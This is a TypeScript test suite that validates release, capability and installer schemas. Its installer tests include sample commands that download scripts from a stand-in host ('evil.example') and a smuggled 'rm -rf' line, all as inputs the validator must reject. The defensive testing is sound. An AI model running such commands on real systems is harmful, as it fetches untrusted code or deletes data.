import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { describe, it } from 'node:test';
import { capabilitySchema, installerSchema, isReleaseUrl, releaseSchema } from '../src/schemas.ts';

const REL = 'https://github.com/Gatumbac/poliharness/releases/download/v1.0.0';
const SHA = 'a'.repeat(64);
const text = { es: 'texto', en: 'text' };

function load(name: string): Array<Record<string, unknown>> {
  return JSON.parse(readFileSync(new URL(`../src/data/${name}.json`, import.meta.url), 'utf8'));
}

function accepts(schema: { safeParse(value: unknown): { success: boolean } }, value: unknown) {
  assert.equal(schema.safeParse(value).success, true, JSON.stringify(value));
}

function rejects(schema: { safeParse(value: unknown): { success: boolean } }, value: unknown) {
  assert.equal(schema.safeParse(value).success, false, JSON.stringify(value));
}

describe('shipped data files', () => {
  it('validate against their schemas', () => {
    for (const entry of load('availability')) accepts(capabilitySchema, entry);
    for (const entry of load('releases')) accepts(releaseSchema, entry);
    for (const entry of load('installer')) accepts(installerSchema, entry);
  });

  it('use unique ids', () => {
    for (const name of ['availability', 'releases', 'installer']) {
      const ids = load(name).map((entry) => entry.id);
      assert.equal(new Set(ids).size, ids.length, `${name} repeats an id`);
    }
  });

  it('list exactly the four platform binaries', () => {
    const ids = load('releases').map((entry) => entry.id);
    assert.deepEqual([...ids].sort(), ['linux-amd64', 'linux-arm64', 'macos-amd64', 'macos-arm64']);
  });

  it('keep every unfinished item free of commands, links and checksums', () => {
    const raw = JSON.stringify([...load('releases'), ...load('installer')]);
    assert.doesNotMatch(raw, /https?:\/\/|sha256|command|steps/i);
  });
});

describe('capabilities', () => {
  const base = { id: 'demo', title: text, summary: text };

  it('accept a planned and an available entry', () => {
    accepts(capabilitySchema, { ...base, state: 'planned' });
    accepts(capabilitySchema, { ...base, state: 'available', confirmedOn: '2026-12-20' });
  });

  it('require a confirmation date when available', () => {
    rejects(capabilitySchema, { ...base, state: 'available' });
  });

  it('reject a confirmation date on a planned entry', () => {
    rejects(capabilitySchema, { ...base, state: 'planned', confirmedOn: '2026-12-20' });
  });

  it('reject dates that are not real', () => {
    rejects(capabilitySchema, { ...base, state: 'available', confirmedOn: '2026-02-30' });
    rejects(capabilitySchema, { ...base, state: 'available', confirmedOn: '20/12/2026' });
  });

  it('require both languages and reject empty text', () => {
    rejects(capabilitySchema, { ...base, state: 'planned', title: { es: 'solo español' } });
    rejects(capabilitySchema, { ...base, state: 'planned', summary: { es: 'texto', en: '   ' } });
  });

  it('reject unknown fields and invalid states', () => {
    rejects(capabilitySchema, { ...base, state: 'planned', extra: true });
    rejects(capabilitySchema, { ...base, state: 'beta' });
  });
});

describe('release URLs', () => {
  it('accept this repository releases', () => {
    assert.equal(isReleaseUrl(`${REL}/poli-linux-amd64.tar.gz`), true);
  });

  it('reject other hosts, schemes and repositories', () => {
    for (const url of [
      'http://github.com/Gatumbac/poliharness/releases/x',
      'https://evil.example/Gatumbac/poliharness/releases/x',
      'https://github.com/Other/poliharness/releases/x',
      'https://github.com/Gatumbac/other/releases/x',
      'https://github.com/Gatumbac/poliharness/archive/x',
      'not a url',
      '',
    ]) {
      assert.equal(isReleaseUrl(url), false, url);
    }
  });

  it('reject path traversal, user info, look-alike hosts and ports', () => {
    for (const url of [
      'https://github.com/Gatumbac/poliharness/releases/../../evil/x',
      'https://github.com/Gatumbac/poliharness/releases/%2e%2e/%2e%2e/evil/x',
      'https://github.com@evil.example/Gatumbac/poliharness/releases/x',
      'https://github.com.evil.example/Gatumbac/poliharness/releases/x',
      'https://github.com:8443/Gatumbac/poliharness/releases/x',
      'https://user:pass@github.com/Gatumbac/poliharness/releases/x',
    ]) {
      assert.equal(isReleaseUrl(url), false, url);
    }
  });
});

describe('releases', () => {
  const planned = { id: 'linux-amd64', state: 'planned', platform: 'linux', arch: 'amd64' };
  const available = {
    ...planned,
    state: 'available',
    url: `${REL}/poli-linux-amd64.tar.gz`,
    sha256: SHA,
    signatureUrl: `${REL}/poli-linux-amd64.tar.gz.sig`,
  };

  it('accept planned and complete available entries', () => {
    accepts(releaseSchema, planned);
    accepts(releaseSchema, available);
  });

  it('reject a planned entry that carries a link or checksum', () => {
    rejects(releaseSchema, { ...planned, url: available.url });
    rejects(releaseSchema, { ...planned, sha256: SHA });
  });

  it('require url, checksum and signature when available', () => {
    for (const field of ['url', 'sha256', 'signatureUrl']) {
      const { [field]: _removed, ...incomplete } = available as Record<string, unknown>;
      rejects(releaseSchema, incomplete);
    }
  });

  it('reject a foreign download or signature host', () => {
    rejects(releaseSchema, { ...available, url: 'https://evil.example/poli.tar.gz' });
    rejects(releaseSchema, { ...available, signatureUrl: 'https://evil.example/poli.sig' });
  });

  it('reject malformed checksums', () => {
    for (const sha256 of ['abc', 'A'.repeat(64), 'g'.repeat(64), `${SHA}0`]) {
      rejects(releaseSchema, { ...available, sha256 });
    }
  });

  it('require the id to match platform and architecture', () => {
    rejects(releaseSchema, { ...planned, id: 'linux-arm64' });
  });
});

describe('installer', () => {
  const verification = {
    instructions: text,
    checksumsUrl: `${REL}/checksums.txt`,
  };
  const step = { label: text, command: 'go build -o bin/poli ./cmd/poli' };
  const available = { id: 'installer', state: 'available', steps: [step], verification };

  it('accept the planned placeholder and a complete available installer', () => {
    accepts(installerSchema, { id: 'installer', state: 'planned' });
    accepts(installerSchema, available);
  });

  it('never let a planned installer carry a command', () => {
    rejects(installerSchema, { id: 'installer', state: 'planned', steps: [step] });
    rejects(installerSchema, { id: 'installer', state: 'planned', command: 'ls' });
  });

  it('require steps and verification when available', () => {
    rejects(installerSchema, { id: 'installer', state: 'available', verification });
    rejects(installerSchema, { id: 'installer', state: 'available', steps: [], verification });
    rejects(installerSchema, { id: 'installer', state: 'available', steps: [step] });
  });

  it('require at least one verification link', () => {
    rejects(installerSchema, { ...available, verification: { instructions: text } });
    accepts(installerSchema, {
      ...available,
      verification: { instructions: text, signatureUrl: `${REL}/poli.sig` },
    });
  });

  it('allow a command URL only inside this repository releases', () => {
    accepts(installerSchema, {
      ...available,
      steps: [{ label: text, command: `curl -fsSLO ${REL}/install.sh` }],
    });
    rejects(installerSchema, {
      ...available,
      steps: [{ label: text, command: 'curl -fsSL https://evil.example/install.sh -o install.sh' }],
    });
    rejects(installerSchema, {
      ...available,
      steps: [{ label: text, command: `curl ${REL}/a.sh -o a.sh && curl http://evil.example/b.sh` }],
    });
  });

  it('reject multi-line and non-ASCII commands', () => {
    rejects(installerSchema, { ...available, steps: [{ label: text, command: 'ls\nrm -rf x' }] });
    rejects(installerSchema, { ...available, steps: [{ label: text, command: 'ls\r' }] });
    rejects(installerSchema, { ...available, steps: [{ label: text, command: ' ls' }] });
    rejects(installerSchema, { ...available, steps: [{ label: text, command: '' }] });
    rejects(installerSchema, { ...available, steps: [{ label: text, command: 'cuırl x' }] });
  });
});
